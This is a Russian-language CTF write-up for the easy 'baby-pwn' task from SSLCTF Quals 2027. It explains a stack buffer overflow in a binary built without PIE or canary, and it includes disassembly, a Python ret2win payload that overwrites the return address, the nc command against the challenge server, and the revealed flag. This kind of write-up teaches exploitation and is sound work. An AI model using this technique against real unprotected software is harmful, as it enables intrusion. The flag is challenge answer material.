---
title: "baby-pwn"
ctf: "SSLCTF QUALS 2027"
date: 2026-11-28
category: pwn
difficulty: easy
points: 1000
flag_format: "SSL_CTF{...}"
author: "anci31d"
---

# baby-pwn

## Summary

ELF64 без PIE и без stack canary: функция `ask_name` читает `0x100` байт в буфер на `0x40`.
В бинарнике есть ни разу не вызываемая функция `reveal_flag`, которая открывает и печатает
`flag.txt`, — достаточно перезаписать сохранённый адрес возврата её адресом. Удалённый
сервис: `nc task.sslctf.ru 20001`.

## Solution

### Шаг 1: найти переполнение и скрытую функцию

Заголовок ELF показывает `Type: EXEC` (нет PIE), а отладочные строки — `-fno-stack-protector`,
то есть адреса фиксированные и canary нет. `main` печатает баннер и зовёт `ask_name`:

```text
0000000000401225 <ask_name>:
  sub    rsp,0x40
  lea    rax,[rbp-0x40]
  mov    edx,0x100        ; читает 0x100 байт...
  call   read@plt         ; ...в буфер на 0x40 байт
```

`nm` выдаёт `00000000004011a6 t reveal_flag` — функция не вызывается ниоткуда: она делает
`open("flag.txt")`, читает до `0x80` байт и пишет их в stdout перед `_exit(0)`.

### Шаг 2: перенаправить выполнение на `reveal_flag`

Без canary payload — это 0x40 байт буфера + 8 байт сохранённого `rbp` = 72 байта заполнителя
и адрес `reveal_flag` в little-endian:

```python
#!/usr/bin/env python3
import struct, sys

payload = b"A" * 72 + struct.pack("<Q", 0x4011A6)  # reveal_flag
sys.stdout.buffer.write(payload)
```

Запуск против удалённого сервиса:

```console
$ python3 exploit.py | nc task.sslctf.ru 20001
== relay 7 // access console ==
name? welcome, AAAA...
SSL_CTF{r3turn2w1n}
```

`reveal_flag` завершается через `_exit(0)` после печати, так что выравнивать стек дальше не нужно.

## Flag

```
SSL_CTF{r3turn2w1n}
```

[← К райтапам SSLCTF QUALS 2027](README.md)
